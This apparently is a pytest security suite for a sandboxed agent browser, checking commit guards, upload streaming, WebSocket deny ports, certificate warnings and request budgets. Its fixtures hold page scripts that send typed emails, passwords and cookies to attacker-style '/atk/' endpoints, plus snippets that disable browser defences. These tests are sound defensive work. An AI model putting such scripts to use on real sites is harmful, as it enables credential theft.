    post = "fetch('/atk/held-upload',{method:'POST',body:'qzbefore-inflight'}).catch(()=>{})"
    lab.script('/twin.js', "onconnect=c=>{c.ports[0].onmessage=e=>{for(let i=0;i<e.data;i++)" + post
                           + ";fetch('/ran?ids=twins-'+e.data)}}")
    lab.page('/held', '<form action="/next"><label>Email address <input type="email" autocomplete="email" '
                      f'oninput="if(!window.sent){{window.sent=1;fetch(\'/release\').then(()=>sw.port.postMessage({twins}))}}">'
                      "</label></form><script>const sw=new SharedWorker('/twin.js');sw.port.start();"
                      f"{post}</script>")


async def type_under_a_guard(lab, tmp_path) -> tuple[dict, dict]:
    service = make_service(tmp_path)
    try:
        opened = await service.open(f'https://{SITE}/held')
        typed = await service.act(opened['session_id'], [
            {'type': 'type', 'ref': ref_for(opened, '"Email address"'), 'text': 'qzprivate@mail.example'}])
        later = await service.act(opened['session_id'], [{'type': 'wait_for_text', 'text': 'never appears',
                                                         'timeout_ms': 3000}])
        await service.close(opened['session_id'])
    finally:
        await service.aclose()
    return typed, later


async def test_a_request_approved_before_the_guard_is_refused_without_stopping_the_guarded_action(
        lab, monkeypatch, tmp_path):
    hold_between_layers(lab, monkeypatch)
    held_page(lab, twins=0)
    typed, later = await type_under_a_guard(lab, tmp_path)
    assert any(h.path == '/release' for h in lab.net.hits), 'the guard was armed and the held request released'
    assert not [h for h in lab.net.hits if h.path == '/atk/held-upload'], 'it is still refused'
    assert 'twins-0' in lab.ran()
    for result in (typed, later):
        assert not result.get('blocked_state_changes') and result.get('status') != 'needs_user_decision', result
    assert later['network'].get('stale_state_changes') == 1, later['network']
    assert later['network']['blocked_requests'] >= 1, later['network']


async def test_twins_of_an_old_approval_from_a_worker_still_stop_the_action(lab, monkeypatch, tmp_path):
    """One old approval excuses one refusal. The same request repeated by a SharedWorker, which route() never sees,
    is counted and reported like any request nobody approved."""
    hold_between_layers(lab, monkeypatch)
    held_page(lab, twins=3)
    typed, later = await type_under_a_guard(lab, tmp_path)
    assert 'twins-3' in lab.ran()
    assert not [h for h in lab.net.hits if h.path == '/atk/held-upload'], 'none of the four may arrive'
    reported = (typed.get('blocked_state_changes') or 0) + (later.get('blocked_state_changes') or 0)
    assert reported == 3, (typed, later)
    assert 'needs_user_decision' in (typed.get('status'), later.get('status')), (typed, later)
    assert later['network'].get('stale_state_changes') == 1, later['network']


async def test_a_login_post_whose_window_closed_on_the_way_is_dropped_and_visible_not_a_commit_stop(
        lab, monkeypatch, tmp_path):
    """The action's OWN request: a script login whose POST (keepalive) is still between the two layers when the page
    navigates. The login's commit replaces the guard, so the POST is refused. The agent is not stopped for a `commit`
    decision it did not cause, and nothing tells it the login worked: the counter shows the drop, the page shows no
    session, and the password never left."""
    directory = secret_dir(tmp_path, monkeypatch)
    hold_between_layers(lab, monkeypatch)
    lab.page('/login', '<form onsubmit="fetch(\'/atk/held-session\',{method:\'POST\',keepalive:true,'
                       'body:new URLSearchParams(new FormData(this))}).catch(()=>{});'
                       'setTimeout(()=>location.assign(\'/home\'),100);return false">'
                       '<label>User <input name="u" autocomplete="username"></label>'
                       '<label>Pass word <input name="p" type="password"></label><button>Sign in</button></form>')
    lab.page('/home', "<h1>Home</h1><p id=who>Not signed in</p><script>fetch('/release')</script>")
    service = make_service(tmp_path)
    try:
        sid, result = await log_in(lab, service, directory, 'held1')
        later = await service.act(sid, [{'type': 'wait_for_text', 'text': 'never appears', 'timeout_ms': 3000}],
                                  snapshot='full')
        await service.close(sid)
    finally:
        await service.aclose()
    assert any(h.path == '/release' for h in lab.net.hits), 'the page navigated and the held POST was released'
    assert not [h for h in lab.net.hits if h.path == '/atk/held-session'], 'the dropped login POST never arrives'
    for step in (result, later):
        assert not step.get('blocked_state_changes') and step.get('stopped_reason') != 'commit', step
    assert later['network'].get('stale_state_changes') == 1, later['network']
    assert 'Not signed in' in snapshot_text(later), 'the agent is shown the page as it is'


# ------------------------------------------------------------------------------------------------ streaming uploads

SIZE = 3 * 1024 * 1024


def run_h2_harness(tmp_path, *, control: bool = False, mode: str = '') -> dict:
    """tests/h2_upload_harness.cjs in a container with the production isolation flags: an HTTP/2 receiver inside it,
    the production guarded launch (or a plain one for the control). `mode`: see the harness."""
    cert, key = netlab.make_certificate(tmp_path)
    image = online.pinned_image()
    name = 'belljar-web-online-h2test-' + uuid.uuid4().hex
    # This exercises the session commit guard, with 15 simultaneous uploads and a 24 MiB blob.
    # Use the session memory budget, not the smaller one-shot fetch budget.
    from belljar_web.session_limits import ShelfLife

    command = online.docker_command(name, image, memory_mb=ShelfLife().memory_mb)
    command[-1:] = ['-e', 'CERT=' + cert.read_text(), '-e', 'KEY=' + key.read_text(),
                    '-e', f'CONTROL={int(control)}', '-e', f'MODE={mode}', '--entrypoint', 'node', image,
                    '-e', (Path(__file__).parent / 'h2_upload_harness.cjs').read_text()]
    try:
        done = subprocess.run(command, capture_output=True, text=True, timeout=90, check=False,
                              stdin=subprocess.DEVNULL)
    finally:
        subprocess.run(['docker', 'rm', '-f', name], capture_output=True, check=False)
    line = next((line for line in done.stdout.splitlines() if line.startswith('RESULT ')), None)
    assert done.returncode == 0 and line, (done.returncode, done.stdout[-2000:], done.stderr[-4000:])
    return json.loads(line.removeprefix('RESULT '))


UPLOADERS = ('dworker', 'main', 'shared')


def test_a_streaming_upload_cannot_keep_sending_after_a_guard_is_armed(tmp_path):
    """A request body that is still being written when the guard is armed was judged before it existed. Upload
    streaming is switched off in the browser; every ordinary body, large ones included, arrives complete."""
    control = run_h2_harness(tmp_path, control=True)
    late = sorted(k for k, row in control['received'].items() if row['late'])
    assert late == [f'stream-{who}' for who in UPLOADERS], f'positive control: late chunks arrive: {control}'
    assert any(line == 'supports true webdriver false' for line in control['pageSays']), control['pageSays']

    guarded = run_h2_harness(tmp_path, control=False)
    received = guarded['received']
    # WebSockets over an HTTP/2 connection that already exists (RFC 8441): with one plain proxy Chromium reuses it ...
    assert [s for s in control['sockets'] if s.startswith('h2 ')] == [f'h2 /ws-{who}' for who in UPLOADERS], \
        f'positive control: {control["sockets"]}'
    # ... and with the guarded launch nothing arrives, by either protocol.
    assert guarded['sockets'] == [], guarded['sockets']
    assert {f'{who} socket-made' for who in UPLOADERS} <= set(guarded['pageSays']), guarded['pageSays']
    assert sorted(k for k, row in received.items() if row['late']) == [], received
    assert [row['head'] for k, row in sorted(received.items()) if k.startswith('stream-')] \
        == ['[object ReadableStream]'] * 3, received
    # navigator.webdriver stays false: Patchright's own blink switch is merged, not replaced
    assert {'supports false webdriver false', 'shared supports false'} <= set(guarded['pageSays']), guarded['pageSays']
    assert {f'{who} enqueued-late' for who in UPLOADERS} <= set(guarded['pageSays']), guarded['pageSays']
    for who in UPLOADERS:
        sizes = {kind: received.get(f'{who}-{kind}', {}).get('bytes') for kind in
                 ('string', 'blob', 'buffer', 'params', 'formdata')}
        assert (sizes['string'], sizes['blob'], sizes['buffer'], sizes['params']) \
            == (SIZE, SIZE, SIZE, SIZE + 2), (who, sizes)
        assert sizes['formdata'] and SIZE < sizes['formdata'] < SIZE + 2000, (who, sizes)
    assert received.get('main-bigblob', {}).get('bytes') == 8 * SIZE, received
    assert all(row['http'] == '2.0' for row in received.values()), 'the receiver really spoke HTTP/2'
    # What child processes were really told: Patchright's own list survives beside the guard's. Only UTILITY processes
    # (the network service among them) can be read this way: Linux shows a zygote child's command line cut short, so a
    # renderer's list is never complete. That renderers have these features off is shown by behaviour instead: the
    # browser-made-request tests above, and `supports false` / `webdriver false` here.
    effective = [set(listed) for listed in guarded['children']]
    assert effective and all({'Reporting', 'WebPayments', 'FedCm', 'HttpsUpgrades', 'AvoidCorsURLLoaderRestartOnRedirect',
                              'BlockOriginHeaderModificationOnRedirect'} <= listed for listed in effective), effective


UPLOAD_KINDS = ('string', 'blob', 'buffer', 'params', 'formdata')
ROUTED = ('dworker', 'main')  # route() sees these; a SharedWorker's requests it never does


def assert_complete(received: dict, who: str) -> None:
    sizes = {kind: received.get(f'{who}-{kind}', {}).get('bytes') for kind in UPLOAD_KINDS}
    assert (sizes['string'], sizes['blob'], sizes['buffer'], sizes['params']) == (SIZE, SIZE, SIZE, SIZE + 2), (who, sizes)
    assert sizes['formdata'] and SIZE < sizes['formdata'] < SIZE + 2000, (who, sizes)


def test_large_uploads_pass_a_guard_that_is_already_armed_only_with_routes_approval(tmp_path):
    """A FULL guard is armed before the page exists, and route() approves every state change (as the login window or a
    handoff gesture would). Every kind of body, the 24 MB many-part blob included, must arrive complete from the page and
    a dedicated worker, and the same run with each approval's last byte changed must send none of them. Nothing here is timed:
    the guard never changes, and the run ends when every upload has reported."""
    armed = run_h2_harness(tmp_path, mode='armed')
    assert armed['settled'], (armed['missing'], armed['pageSays'])
    received = armed['received']
    for who in ROUTED:
        assert_complete(received, who)
    assert received.get('main-bigblob', {}).get('bytes') == 8 * SIZE, received
    assert all(row['http'] == '2.0' for row in received.values()), 'the receiver really spoke HTTP/2'
    # In the same run: the SharedWorker's uploads, which route() never saw and so never approved, are all refused.
    shared = sorted(f'shared-{kind}' for kind in UPLOAD_KINDS)
    assert sorted(armed['refused']) == shared and set(armed['refused'].values()) == {'commit_window'}, armed['refused']
    assert not [name for name in received if name.startswith('shared-')], received
    assert (armed['blocked'], armed['stale']) == (len(shared), 0), armed

    # Negative control: the same run without route()'s approval. Nothing arrives; every upload is a counted refusal.
    unapproved = run_h2_harness(tmp_path, mode='armed-unapproved')
    assert unapproved['settled'], (unapproved['missing'], unapproved['pageSays'])
    everything = sorted([f'{who}-{kind}' for who in UPLOADERS for kind in UPLOAD_KINDS] + ['main-bigblob'])
    assert unapproved['received'] == {}, unapproved['received']
    assert sorted(unapproved['refused']) == everything, unapproved['refused']
    assert set(unapproved['refused'].values()) == {'commit_window'} and unapproved['blocked'] == len(everything)
    assert {f'{who} {kind} failed' for who in UPLOADERS for kind in UPLOAD_KINDS} <= set(unapproved['pageSays'])

    # The approval is bound to the whole body: the same address and method, with only the last byte different, is refused.
    tampered = run_h2_harness(tmp_path, mode='armed-tampered')
    assert tampered['settled'], (tampered['missing'], tampered['pageSays'], tampered['refused'], tampered['received'])
    assert tampered['received'] == {}, tampered['received']
    assert sorted(tampered['refused']) == everything, tampered['refused']
    assert set(tampered['refused'].values()) == {'commit_window'} and tampered['blocked'] == len(everything)


def test_a_large_upload_whose_guard_was_replaced_on_the_way_is_refused_as_stale(tmp_path):
    """The 24 MB blob is approved by route() under one guard, and the guard's token is replaced before route() lets it
    continue (inside the handler, so the order is fixed). The layer under it must recognise it as the request the old
    guard approved: refused, and not one of the new guard's blocked state changes."""
    rotated = run_h2_harness(tmp_path, mode='armed-rotated')
    assert rotated['settled'], rotated['pageSays']
    refused, received = rotated['refused'], rotated['received']
    assert refused.get('main-bigblob') == 'stale_approval' and 'main-bigblob' not in received, refused
    shared = sorted(f'shared-{kind}' for kind in UPLOAD_KINDS)
    assert sorted(name for name, reason in refused.items() if reason == 'commit_window') == shared, refused
    assert rotated['blocked'] == len(shared), 'only what route() never approved counts against the new guard'
    # Every other upload was either through before the token changed (and is complete) or caught by the change too.
    for who in ROUTED:
        for kind in UPLOAD_KINDS:
            name = f'{who}-{kind}'
            assert (name in received) != (refused.get(name) == 'stale_approval'), (name, refused, received)
    assert rotated['stale'] == sum(reason == 'stale_approval' for reason in refused.values()) >= 1, rotated


# ------------------------------------------------------------------------------------------------ deny port, unmasked

# HARNESS-ONLY: Patchright's page-level WebSocket mock is not installed. With it, `new WebSocket()` in a page throws
# before anything reaches the network (R-S40), which would hide whether the deny port works at all.
NO_PAGE_MOCK = (';{const inner=chromium.launch;chromium.launch=async o=>{const b=await inner(o),n=b.newContext.bind(b);'
                'b.newContext=async c=>{const x=await n(c);x.routeWebSocket=async()=>{};return x};return b};}')


@pytest.mark.parametrize('mode', ['fetch', 'session'])
async def test_the_deny_port_itself_stops_a_main_document_websocket(lab, monkeypatch, tmp_path, mode):
    from evals.security import drivers

    monkeypatch.setattr(drivers, 'GUARD_JS', drivers.GUARD_JS + NO_PAGE_MOCK)
    lab.containers.install(monkeypatch, control=False)
    lab.page('/frame', f"<script>const w=new WebSocket('wss://{SOCK}/atk/frame-ws');fetch('/ran?ids=frame-made')</script>")
    lab.page('/ws', "<iframe src='/frame'></iframe><script>"
                    f"const w=new WebSocket('wss://{SOCK}/atk/main-ws');fetch('/ran?ids=main-made');"
                    "w.onerror=()=>fetch('/ran?ids=main-error');w.onopen=()=>fetch('/ran?ids=main-open');"
                    "fetch('/hold')</script>")
    await visit(lab, tmp_path, '/ws', mode, 4)
    assert {'main-made', 'frame-made', 'main-error'} <= lab.ran(), f'the native constructor ran: {lab.ran()}'
    assert 'main-open' not in lab.ran() and lab.sockets() == [], lab.sockets()
    assert not any(host == SOCK for host, _, _ in lab.net.relay), 'no tunnel was ever asked for'
    defences_off(lab, monkeypatch)
    # On a slow runner the page can close before the frame's socket is dialled. Hits add up over the visits, and only this
    # control is repeated: the assertions above, with the defences on, get one visit.
    for _ in range(3):
        await visit(lab, tmp_path, '/ws', mode, 4)
        if lab.sockets() == ['frame-ws', 'main-ws']:
            break
    assert lab.sockets() == ['frame-ws', 'main-ws'], f'positive control: {lab.sockets()}, ran: {lab.ran()}'


# ------------------------------------------------------------------------------------------------ fail closed

# HARNESS-ONLY sabotage, standing in for a Chromium or Playwright update that stops honouring one of the layers.
BREAK_SOCKET_RULE = r''';const __l=chromium.launch;chromium.launch=o=>__l({...o, args:(o.args||[]).map(a=>
a.startsWith('--proxy-server=')?a.replace(/;socks=.*$/,''):a)});'''
BREAK_BACKSTOP = r''';const __l=chromium.launch;chromium.launch=async o=>{const b=await __l(o);
const n=b.newBrowserCDPSession.bind(b);b.newBrowserCDPSession=async()=>{const c=await n(),send=c.send.bind(c);
c.send=(m,p)=>m==='Fetch.enable'?Promise.resolve({}):send(m,p);return c};return b};'''


# A second --disable-features (what a changed Patchright default would look like) would silently replace one list.
SECOND_FEATURE_LIST = r''';const __l=chromium.launch;chromium.launch=o=>__l({...o, args:[...(o.args||[]),
'--disable-features=SomethingElse']});'''


@pytest.mark.parametrize('sabotage', [BREAK_SOCKET_RULE, BREAK_BACKSTOP, SECOND_FEATURE_LIST],
                         ids=['socket-rule', 'backstop', 'second-feature-list'])
async def test_a_layer_that_cannot_be_verified_means_no_browsing_at_all(lab, monkeypatch, tmp_path, sabotage):
    from session_harness import use_fixtures

    ignore_certificate = ("const __c=chromium.launch;chromium.launch=o=>__c({...o,args:[...(o.args||[]),"
                          "'--ignore-certificate-errors']})")
    use_fixtures(monkeypatch, {}, hosts=(), guard_js=ignore_certificate + sabotage)
    lab.page('/never', "<script>fetch('/atk/page-ran')</script>")
    fetched = await online.render(f'https://{SITE}/never')
    assert fetched['status'] == 'unavailable' and fetched['error_kind'] == 'network_guard', fetched
    assert fetched['phase'] == 'browser_launch'
    service = make_service(tmp_path)
    try:
        opened = await service.open(f'https://{SITE}/never')
    finally:
        await service.aclose()
    assert opened['status'] != 'ok' and not (opened.get('snapshot') or {}).get('text'), opened
    # (a session has no `network_guard` kind: the host knows it as any other failed start)
    assert (opened.get('reason'), opened.get('error_kind')) == ('open_failed', 'browser_failure'), opened
    assert lab.net.hits == [] and lab.net.dials == [], 'nothing may leave the browser, the self-check included'


# ------------------------------------------------------------------------------------------------ certificate warnings

# HARNESS-ONLY: the second layer switched off (the container treats no page as an error page), so the managed policy
# is judged on its own. This browser does NOT get --ignore-certificate-errors: the receiver's certificate is untrusted.
NO_ERROR_PAGE_GUARD = r";require('/opt/app/session_guards.cjs').isErrorPage=()=>false;"


def untrusted_certificate(lab, monkeypatch, guard_js=''):
    """A start page served inside the browser (so no TLS) with a link to a page whose certificate Chromium refuses."""
    from session_harness import page, use_fixtures

    start = (f"<p>{FILLER}</p><script>document.cookie='sid=fake-cookie; Secure; Path=/'</script>"
             "<a href='/untrusted'>Next</a>")
    use_fixtures(monkeypatch, {'/fx/start': page(start)}, hosts=(SITE,), guard_js=guard_js)
    lab.page('/untrusted', '<p>BODY FROM THE UNVERIFIED SERVER</p>')


async def to_the_warning(service):
    opened = await service.open(f'https://{SITE}/fx/start')
    sid = opened['session_id']
    return sid, await service.act(sid, [{'type': 'click', 'ref': ref_for(opened, 'Next')}])


def assert_an_empty_error_page(warning):
    assert warning['url'].startswith('chrome-error:') and warning['snapshot']['nodes'] == 0, warning
    assert 'private' not in snapshot_text(warning), snapshot_text(warning)


def policy_without_the_certificate_setting(monkeypatch, tmp_path):
    """HARNESS-ONLY: the image's policy file replaced by one with only the preloading setting (without that one the
    product would refuse to browse at all). Call after `untrusted_certificate`, whose wrapper this one goes around."""
    from evals.security.drivers import POLICY_DIR

    policy = tmp_path / 'belljar.json'
    policy.write_text(json.dumps({'NetworkPredictionOptions': 2}))
    policy.chmod(0o444)
    harnessed = asyncio.create_subprocess_exec

    async def create(*command, **kwargs):
        if command[:2] == ('docker', 'run') and command[-1].startswith('sha256:'):
            command = (*command[:-1], '-v', f'{policy}:{POLICY_DIR}/belljar.json:ro', command[-1])
        return await harnessed(*command, **kwargs)

    monkeypatch.setattr(asyncio, 'create_subprocess_exec', create)


async def advanced_then_proceed(service, sid, warning) -> str:
    """Clicks through Chromium's warning as far as it lets the agent. Returns everything the agent was shown."""
    shown = [snapshot_text(warning)]
    for label in ('button "Advanced"', 'link "Proceed to'):
        if label not in shown[-1]:
            break
        result = await service.act(sid, [{'type': 'click', 'ref': ref_for({'snapshot': {'text': shown[-1]}}, label)}],
                                   snapshot='full')
        # a click that was refused would make "no way through" true for the wrong reason
        assert result['results'][0]['outcome'] == 'done', result
        shown.append(snapshot_text(result))
    return '\n'.join(shown)


async def test_a_certificate_warning_offers_nothing_and_only_back_is_allowed(lab, monkeypatch, tmp_path):
    untrusted_certificate(lab, monkeypatch)
    service = make_service(tmp_path)
    try:
        sid, warning = await to_the_warning(service)
        assert_an_empty_error_page(warning)
        # Tab then Enter reaches a link that has no ref, so the keys themselves are refused
        for action in ({'type': 'press', 'key': 'Tab'}, {'type': 'scroll', 'direction': 'down'}):
            refused = await service.act(sid, [action], snapshot='full')
            assert refused['results'][0]['error_kind'] == 'error_page', (action, refused)
            assert '[e' not in snapshot_text(refused), refused
        # Enter on nothing is already stopped by the host, before the container is asked
        entered = await service.act(sid, [{'type': 'press', 'key': 'Enter'}], snapshot='full')
        assert entered['results'][0]['outcome'] != 'done' and '[e' not in snapshot_text(entered), entered
        back = await service.act(sid, [{'type': 'back'}], snapshot='full')
        assert back['results'][0]['outcome'] == 'done' and 'link "Next"' in snapshot_text(back), back
        await service.close(sid)
    finally:
        await service.aclose()
    assert lab.net.hits == [], 'nothing reaches the server whose certificate was refused'


async def test_the_managed_policy_alone_removes_the_way_past_a_certificate_warning(lab, monkeypatch, tmp_path):
    untrusted_certificate(lab, monkeypatch, guard_js=NO_ERROR_PAGE_GUARD)
    service = make_service(tmp_path)
    try:
        sid, warning = await to_the_warning(service)
        shown = await advanced_then_proceed(service, sid, warning)
        assert 'Your connection is not private' in shown, f'the warning must be readable for this check: {shown}'
        await service.close(sid)
    finally:
        await service.aclose()
    assert 'Proceed to' not in shown and 'UNVERIFIED' not in shown, shown
    assert lab.net.hits == [], lab.net.hits


async def test_the_error_page_rule_alone_stops_a_click_through(lab, monkeypatch, tmp_path):
    """The policy lacks the certificate setting, so Chromium does offer a way past (see the control below)."""
    untrusted_certificate(lab, monkeypatch)
    policy_without_the_certificate_setting(monkeypatch, tmp_path)
    service = make_service(tmp_path)
    try:
        sid, warning = await to_the_warning(service)
        assert_an_empty_error_page(warning)
        for _ in range(6):
            refused = await service.act(sid, [{'type': 'press', 'key': 'Tab'}], snapshot='full')
            assert refused['results'][0]['error_kind'] == 'error_page', refused
        await service.close(sid)
    finally:
        await service.aclose()
    assert lab.net.hits == [], lab.net.hits


async def test_control_without_both_layers_the_warning_can_be_clicked_through(lab, monkeypatch, tmp_path):
    """Positive control: the same clicks DO send the cookie when the policy file lacks the setting and the second
    layer is off."""
    untrusted_certificate(lab, monkeypatch, guard_js=NO_ERROR_PAGE_GUARD)
    policy_without_the_certificate_setting(monkeypatch, tmp_path)
    service = make_service(tmp_path)
    try:
        sid, warning = await to_the_warning(service)
        shown = await advanced_then_proceed(service, sid, warning)
        await service.close(sid)
    finally:
        await service.aclose()
    assert warning['url'].startswith('chrome-error:') and 'Proceed to' in shown and 'UNVERIFIED' in shown, shown
    assert [(h.path, h.cookie) for h in lab.net.hits] == [('/untrusted', 'sid=fake-cookie')], lab.net.hits


# ------------------------------------------------------------------------------------------------ budgets

async def test_requests_route_never_sees_still_count_against_the_fetch_cap(lab):
    """The fetch browser refuses request 161. SharedWorker requests are invisible to route(), so they need their own
    count."""
    lab.script('/many.js', shared(f"for(let i=0;i<260;i++)fetch('https://{SINK}/atk/n'+i,{{mode:'no-cors'}}).catch(()=>{{}})"))
    lab.net.serve(SITE, '/hold', delay=5)
    lab.page('/budget', "<script>new SharedWorker('/many.js');fetch('/hold').catch(()=>{})</script>")
    result = await render(f'https://{SITE}/budget')
    arrived = len([h for h in lab.net.hits if h.path.startswith('/atk/n')])
    assert 50 <= arrived <= 160, f'{arrived} worker requests arrived against a cap of 160'
    assert result['network']['blocked_requests'] >= 100


async def test_redirect_hops_still_do_not_spend_the_fetch_cap(lab):
    """route() never counted redirect hops, so the count under it must not either: 110 requests that each redirect
    once are 111 requests against the cap of 160, and all of them arrive."""
    for i in range(110):
        lab.net.serve(SINK, f'/atk/hop{i}', status=302, headers=(('Location', f'/atk/final{i}'),))
    lab.net.serve(SITE, '/hold', delay=5)
    lab.page('/redirects', f"<script>for(let i=0;i<110;i++)fetch('https://{SINK}/atk/hop'+i,{{mode:'no-cors'}})"
                           ".catch(()=>{});fetch('/hold').catch(()=>{})</script>")
    result = await render(f'https://{SITE}/redirects')
    arrived = len({h.path for h in lab.net.hits if h.path.startswith('/atk/final')})
    assert arrived == 110 and result['network']['blocked_requests'] == 0, (arrived, result['network'])


async def test_requests_route_never_sees_end_a_session_that_spends_its_budget(lab, tmp_path):
    many_from_a_shared_worker(lab, f"fetch('https://{SINK}/atk/n'+i,{{mode:'no-cors'}})")
    service = make_service(tmp_path, requests=60)
    try:
        opened = await service.open(f'https://{SITE}/budget')
        later = {}
        if opened.get('session_id'):
            later = await service.act(opened['session_id'], [{'type': 'wait_for_text', 'text': 'never appears',
                                                             'timeout_ms': 2000}])
            await service.close(opened['session_id'])
    finally:
        await service.aclose()
    arrived = len([h for h in lab.net.hits if h.path.startswith('/atk/n')])
    # The lower bound proves the worker ran: "at most 60" alone also holds for a worker that never started.
    assert FIRST_WAVE <= arrived <= 60, f'{arrived} worker requests arrived against a session budget of 60'
    assert 'budget_exhausted' in (opened.get('status'), later.get('status')), (opened, later)
